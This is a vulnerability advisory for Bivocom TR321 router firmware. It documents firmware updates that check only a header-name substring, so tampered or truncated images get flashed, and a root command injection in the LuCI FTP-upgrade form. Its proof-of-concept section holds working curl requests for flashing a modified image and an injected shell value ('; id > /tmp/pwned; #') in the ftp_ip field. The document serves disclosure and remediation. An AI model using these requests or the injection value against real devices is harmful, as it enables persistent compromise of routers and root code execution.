# Bivocom TR321 — Firmware upgrade has no signature or integrity verification (64-byte header name substring match only); FTP-upgrade form fields reach the shell as root

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-345 (Insufficient Verification of Data Authenticity) — ancillary finding in same controller: CWE-78 (OS Command Injection) |
| CVSS 3.1 | 7.2 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `Firmware-of-TR321.zip` → `Bivocom321-B1-21.1.0.22.img` (TR321-B, MT7628, Linux 3.10.14, OpenWrt 15.05, build 2024-01-16); TR321-A `Bivocom321-21.1.1.50.img` is weaker still |
| SHA-256 | zip `e181c23be01db579e1d751759a2a731ec02917d0462d10244490c40694e77cfe`; TR321-B image `0643b5c0829a9bcb0385f93c0be0cb2974ed9e47433516384fa410391dddcd06`; TR321-A image `9a7065ce8566fcd4021869882d05eca5ef650deb60cd099842dfab06a83d7266` |
| Vendor | Bivocom |
| Firmware ID | B06-15 |
| Report date | 2026-12-29 |

## CVE Submission Summary
Bivocom TR321 routers perform no cryptographic signature or integrity verification before flashing firmware: the entire update chain relies on `usr/sbin/verify_image` matching the substring `MT7628` inside the 64-byte U-Boot header name. An authenticated `admin` user can therefore flash arbitrarily modified or truncated firmware for persistent device compromise, and an ancillary command injection in the LuCI FTP-upgrade handler executes shell commands directly as root. Dynamic testing under QEMU confirmed that tampered and truncated images pass both the CLI and web checks and reach the flash command, and that the FTP-upgrade injection executes with `uid=0`.

- **Affected Product & Firmware:** Bivocom TR321-B (`Bivocom321-B1-21.1.0.22.img`, MT7628, OpenWrt 15.05); TR321-A (`Bivocom321-21.1.1.50.img`) is also affected, checking only the two-byte U-Boot magic `2705`.
- **Vulnerability Type & CWE:** CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-345 (Insufficient Verification of Data Authenticity); ancillary CWE-78 (OS Command Injection in `ftp_upgrade`).
- **Vulnerable Component / Function:** `usr/sbin/verify_image` invoked via `platform_check_image` (`lib/upgrade/platform.sh`) and `/sbin/sysupgrade`; `action_ftp_upgrade()` in `usr/lib/lua/luci/controller/admin/administrate.lua` (lines 322, 391–396).
- **Attack Vector & Preconditions:** Authenticated `admin` session over the LuCI web interface or CLI `sysupgrade` (CVSS 3.1: 7.2); plaintext FTP/TCP OTA replacement is additionally conditional on the `upgrade.conf.md5` check not enforcing a 32-character digest.
- **Confirmed Impact:** Flashing of tampered firmware via `mtd write ... Firmware` for persistent root-level control, plus immediate OS command execution as `uid=0(root)` via shell metacharacters in `ftp_upgrade` form fields.

## Summary
Before Bivocom TR321 routers write a new firmware image to the `Firmware` flash partition, the only check
on the web-upload and `sysupgrade` paths is the vendor tool `usr/sbin/verify_image`: it reads the first
64 bytes of the file (the U-Boot image header) and searches the image-name field for the platform string
`MT7628`. It does not verify the header CRC, any payload CRC, a MAC or a signature - no such mechanism exists
anywhere in the update chain. An image whose kernel and root filesystem bytes were modified, or a file
truncated to 1 MiB, therefore passes the check and is handed to `mtd write`. Statically, the cloud OTA client `upgraded` also hands downloaded images directly to `/sbin/sysupgrade`
(`firmware_verify` is unreferenced dead code) over plain FTP or an unencrypted TCP protocol; however, because
`upgraded` compares a 32-character `upgrade.conf.md5` when present, unauthenticated on-path OTA replacement
depends on an unverified precondition (either `upgrade.conf.md5` being shorter than 32 characters/omitted or
compromise of the remote-management channel that supplies it).
As a separate ancillary vulnerability (CWE-78, warranting distinct CVE tracking) in the same LuCI upgrade
controller, `action_ftp_upgrade()` concatenates unsanitised form fields into a `curl` shell command running as
root (`uid=0`).

## Vulnerability Details
**Update flow (TR321-B).** Web: `usr/lib/lua/luci/controller/admin/administrate.lua:204 action_upgrade()`
saves the uploaded file as `/tmp/firmware.img` (file handler, lines 251-263). Step 1 calls `image_supported()`
(lines 213-221): `os.execute(". /lib/functions.sh; include /lib/upgrade; platform_check_image %q >/dev/null")`.
Step 2 (lines 289-298) runs `fork_exec("sleep 1; killall dropbear uhttpd; sleep 1; /sbin/sysupgrade %s %q")`
(`fork_exec` at lines 578-598 ends in `nixio.exec("/bin/sh", "-c", command)`). CLI: `/sbin/sysupgrade <image>`.
Both converge in `sbin/sysupgrade:184-194`, which runs `platform_check_image "$ARGV"` and, on success,
`do_upgrade` (`sysupgrade:240`, `lib/upgrade/common.sh:245-251`) → `platform_do_upgrade`.

![image](image/1.png)

`lib/upgrade/platform.sh:3-12` picks `ARCH=MT7628` (`MT7621` if `/proc/cpuinfo` mentions it) and returns the
exit status of `verify_image $1 $ARCH`. Lines 14-19 then write the whole file: `mtd write $1 Firmware; reboot`.

**The complete "verification": `usr/sbin/verify_image` (3,047 B, MIPS32 LE).** `main` at 0x400670 - the file
is opened, **one** `read(fd, buf, 0x40)` is issued, the buffer is copied, the 32-byte name at header offset 0x20
is printed, and `strstr(name, argv[2])` decides the result: exit 0 when the platform string occurs anywhere in
the name, 1 otherwise. Besides the C runtime it imports only `puts, printf, memcpy, strstr, read, open, close`;
there is no CRC or cryptographic call.

![image](image/2.png)

The header CRC and kernel data CRC stored in the image (0x7FAC7426 / 0xE6B56F7F, both correct for the vendor
file, see `poc/make_poc.py parse`) are never evaluated by this chain. A CRC-32 tool, `usr/sbin/firmware_verify`,
ships in the image but is not called by `platform.sh` or `sysupgrade`; in the OTA client `upgraded` its wrapper
(function at 0x4023c8, format string `firmware_verify %s` at 0x40360c) has no caller at all - 0 `jal` and 0
pointer words among the 240 `jal` instructions - whereas the flash routine at 0x40242c
(`system("/sbin/sysupgrade %s", "/tmp/image")`, strings 0x403638 / 0x403650) is called from the FTP path
(0x4020b8) and from the private-protocol path (0x402be8) with no check in between
(`emulation_evidence/static/upgraded_xrefs.txt`).

**OTA paths (static).** `upgraded` fetches `ftp://%s:%s@%s:%d/%s` (0x4033a4) - credentials in clear text,
also logged via `url is [%s]` (0x4033bc) - compares an MD5 only when `upgrade.conf.md5` is 32 characters
long (expected value itself delivered by the remote-management channel), or receives the image through a
window-framed TCP protocol from `upgrade.conf.server:port` (default `isodev.picp.net:9010`, `dev_id 88888888`)
and flashes it straight away. The client is started by the remote-management service
(`etc/init.d/remote_configure`, `remote_configured2` strings 291-295: `get:upgrade` → `killall -q upgraded`,
`/usr/sbin/upgraded`, `kill -SIGUSR2 $(pgrep upgraded)`).

**TR321-A.** `lib/upgrade/platform.sh:34-47` only compares the first two bytes of the file with the U-Boot
magic `2705`; the root filesystem contains no `verify_image` at all.

**Second issue: command injection in the FTP upgrade (`administrate.lua:322 action_ftp_upgrade()`).**
When the form sends `ftp_flash=2`, lines 391-396 build `curl ftp://<ip>:<port>/<path> -u <user>:<pass> -o
/tmp/firmware.img >/dev/null` from four raw `luci.http.formvalue()` results and pass it to
`luci.sys.call(cmd)`, which is `os.execute(...) / 256` (`usr/lib/lua/luci/sys.lua:55-56`). uhttpd runs with
uid 0, so a value such as `127.0.0.1; id > /tmp/pwned; #` executes as root.

![image](image/3.png)

**Related hard-coded state in the same image** (static, not exploited here): `etc/shadow:1` ships one MD5-crypt
root hash for every device of this firmware (plaintext not recovered), `etc/config/system:7` `sms_password 'admin'`, `:20` `enable_telnet 1`.

## Proof of Concept
`poc/make_poc.py` (standard library only) derives the test files from the vendor TR321-B image:

| File | Built with | Difference from the vendor image |
|---|---|---|
| `tampered.img` (9,961,408 B) | `tamper` | byte @0x100000 (kernel) `EF→10`, byte @0x201000 (squashfs) `EC→13`; 64-byte header untouched |
| `truncated.img` (1,048,576 B) | `truncate` | first 1 MiB of the 9.5 MiB file |
| `renamed.img` | `rename` | header name `1 MIPS MT7628 Linux-3.10.14` → `1 MIPS XXXXXX Linux-3.10.14` (negative control) |

On the device (web entry; LuCI accepts only the `admin` account, `usr/lib/lua/luci/controller/admin/index.lua:28`):

```sh
curl -c jar -d 'username=admin&password=<pw>' http://<device>/cgi-bin/luci      # session cookie + ;stok=<token>
curl -b jar -F 'image=@tampered.img' 'http://<device>/cgi-bin/luci/;stok=<token>/admin/administrate/router_upgrade'
#   -> 200 "Flash Firmware - Verify ... Click "Proceed" below to start the flash procedure. Checksum: 9f1db829..."
curl -b jar -d 'step=2' -d 'keep=1' 'http://<device>/cgi-bin/luci/;stok=<token>/admin/administrate/router_upgrade'
#   -> /sbin/sysupgrade /tmp/firmware.img -> platform_check_image (passes) -> mtd write /tmp/firmware.img Firmware
# CLI (root shell): sysupgrade -T /tmp/tampered.img; echo $?     -> prints the image name, exit status 0
# command injection, same session:
curl -b jar --data-urlencode 'save_config=2' --data-urlencode 'ftp_flash=2' \
     --data-urlencode 'ftp_ip=127.0.0.1; id > /tmp/pwned; #' --data-urlencode 'ftp_port=21' \
     --data-urlencode 'ftp_path=/x.img' --data-urlencode 'ftp_username=a' --data-urlencode 'ftp_password=b' \
     'http://<device>/cgi-bin/luci/;stok=<token>/admin/administrate/ftp_upgrade'   # -> /tmp/pwned: uid=0
```

Unauthenticated requests cannot reach the flash logic: an unauthenticated GET to the upgrade URL returns the
LuCI login form, while an unauthenticated multipart POST is terminated by `uhttpd` with `502 Bad Gateway`
without invoking `sysupgrade` or `mtd`.

## Impact
Anyone who can authenticate as `admin` to the LuCI web interface (or has a shell on the device) can flash
arbitrary firmware (`7.2` `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`): the complete kernel and root
filesystem are handed to `mtd write` after checking only the `MT7628` substring in the 64-byte U-Boot header,
giving persistent control of the router. On the static OTA path (`upgraded`), unauthenticated on-path
replacement over plaintext FTP/TCP (`8.1` `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`) is conditional on
`upgrade.conf.md5` not enforcing a valid 32-character digest (or on the attacker also controlling the unverified
`remote_configured2` channel that sets `upgrade.conf.md5`).

Separately (ancillary CWE-78 finding in `administrate.lua:391-396`), the authenticated `ftp_upgrade` form
provides immediate OS command execution as `uid=0` (`7.2` `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`) and
logs FTP credentials in clear text.

## Suggested Remediation
1. Sign release images (e.g. Ed25519/ECDSA over a digest of the header and payload) and verify the signature in
   `platform_check_image` against a vendor public key kept outside the updatable partition, before anything is
   written; drop an image that fails instead of falling back to a name match.
2. Replace the substring test by full validation of the image: header CRC, payload length and CRC for every
   part, platform/hardware identifier read from a structured field - and do not ship unused checkers such as
   `firmware_verify`; remove `sysupgrade -F` from the web path.
3. Download OTA images only over TLS with certificate validation, pass the FTP-upgrade fields as arguments to
   `curl` via an argument array (`nixio.exec`) instead of a shell string, and stop logging credentials.

## Emulation Verification
**Level 1 - full-system QEMU** (`qemu-system-mipsel` 10.2.1, Malta/24Kf, Debian kernel
`vmlinux-4.19.0-21-4kc-malta`, vendor TR321-B root filesystem packed as the ram disk, unmodified vendor
`/sbin/init` as PID 1; `rdinit=/lab/start` starts a serial transcript logger alongside it). The guest reported the
boot complete at uptime 26 s; the network was ready 28.5 s after QEMU started. HTTP requests were sent from the
host through `hostfwd` to `192.168.1.1:80`. The run is reproduced by `poc/emu_run.py`; complete logs are in
`emulation_evidence/poc_fullsystem/final/`.

```sh
~/.conda/envs/iotverify/bin/python poc/emu_run.py --rootfs _work/B/rootfs --img-dir _work/poc_img \
      --out <run dir> --work <scratch>       # builds the ram disk, boots, logs in, uploads, injects, flashes
# qemu-system-mipsel -name B06-15-poc -no-user-config -M malta -cpu 24Kf -accel tcg -m 384 -no-reboot \
#   -kernel ~/datasets/kernels/vmlinux-4.19.0-21-4kc-malta -initrd <scratch>/lab-initrd.cpio.gz \
#   -append 'console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs panic=0 loglevel=7' -display none -monitor none \
#   -serial file:...console_ttyS0.log -serial file:...transcript_ttyS1.log \
#   -nic user,model=pcnet,restrict=on,net=192.168.1.0/24,host=192.168.1.2,hostfwd=tcp:127.0.0.1:<port>-192.168.1.1:80
```

Test environment setup in the emulated ram disk: `sbin/mtd` wrapped by a logging shim that records its arguments
and then runs the vendor binary (`/lab/mtd.real`); the `admin` password set to a known value in the RAM copy of
`/etc/shadow`; test harness scripts, the PoC images and the `mii`/`pcnet32` modules placed under `/lab`.

Observed (five complete runs on 2026-12-29 between 06:57 and 07:20 with identical results; the final run is archived):

* CLI: `sysupgrade -T` exits 0 for the vendor image, **for the tampered image and for the 1 MiB truncation**;
  only the renamed control fails (`Image check 'platform_check_image' failed.`, exit 1). `firmware_verify`,
  run by hand on the tampered image, rejects it with exit 1 at the kernel data CRC check
  (`Check CRC Failed,crc: 0xc0e920e8, csm: 0xe6b56f7f`) - the check exists in the image but is not wired into the upgrade.
* Web: without a session the upgrade URL returns the LuCI login form ("Authorization Required"). With an
  `admin` session the renamed control is rejected ("does not contain a supported format"); **the tampered image
  and the 1 MiB truncation are both accepted** and the "Flash Firmware - Verify" page with a "Proceed" button is
  returned. Step 2 answers "The system is flashing now." and the vendor chain then calls
  `mtd write /tmp/firmware.img Firmware` with the tampered bytes (md5 `9f1db829…` on host and guest), followed
  by `reboot` (`reboot: Restarting system` in the kernel log).
* Command injection: the `ftp_ip` payload created `/tmp/pwned` containing `uid=0(admin) gid=0(root)`,
  `Uid: 0 0 0 0` (`Name: sh`, `PPid: 1222`).

![image](image/4_emulation.png)

![image](image/5_emulation.png)

**Level 2 - qemu-user.** `poc/qemu_user_verify.sh` runs the vendor `verify_image` under `qemu-mipsel -L`:
exit 0 for vendor, tampered and truncated images, exit 1 for the renamed image (also for a lower-case platform
argument; an empty argument passes); `-strace` shows a single `open()` and one `read(3, buf, 64)` (`emulation_evidence/poc_qemu_user/verify_image_qemu_user.txt`).

| Claim | Static | Dynamic |
|---|---|---|
| Only a substring of the 64-byte header name is checked | confirmed (images 1, 2) | confirmed: tampered and truncated images pass `sysupgrade -T`, `verify_image` and the web upload |
| Nothing is verified before the flash step | `platform.sh:14-19` | confirmed: `mtd write /tmp/firmware.img Firmware` invoked with the tampered image |
| CRC tool exists but is unused by the chain | xref check, 0 callers | confirmed: `firmware_verify` rejects the same tampered image the chain flashes |
| FTP-upgrade fields reach the shell as root | `administrate.lua:391-396` | confirmed: injected `id` ran with uid 0 |

## References
- Firmware URL: https://www.bivocom.com/wp-content/uploads/2024/03/Firmware-of-TR321.zip
- Firmware ID: B06-15
- Evidence: `emulation_evidence/poc_fullsystem/final/` (serial logs, HTTP requests/responses, `run.json`, QEMU
  command), `emulation_evidence/poc_qemu_user/`, `emulation_evidence/static/` (listings, xref check, hashes);
  reproduction scripts in `poc/` (`poc/README.md`)
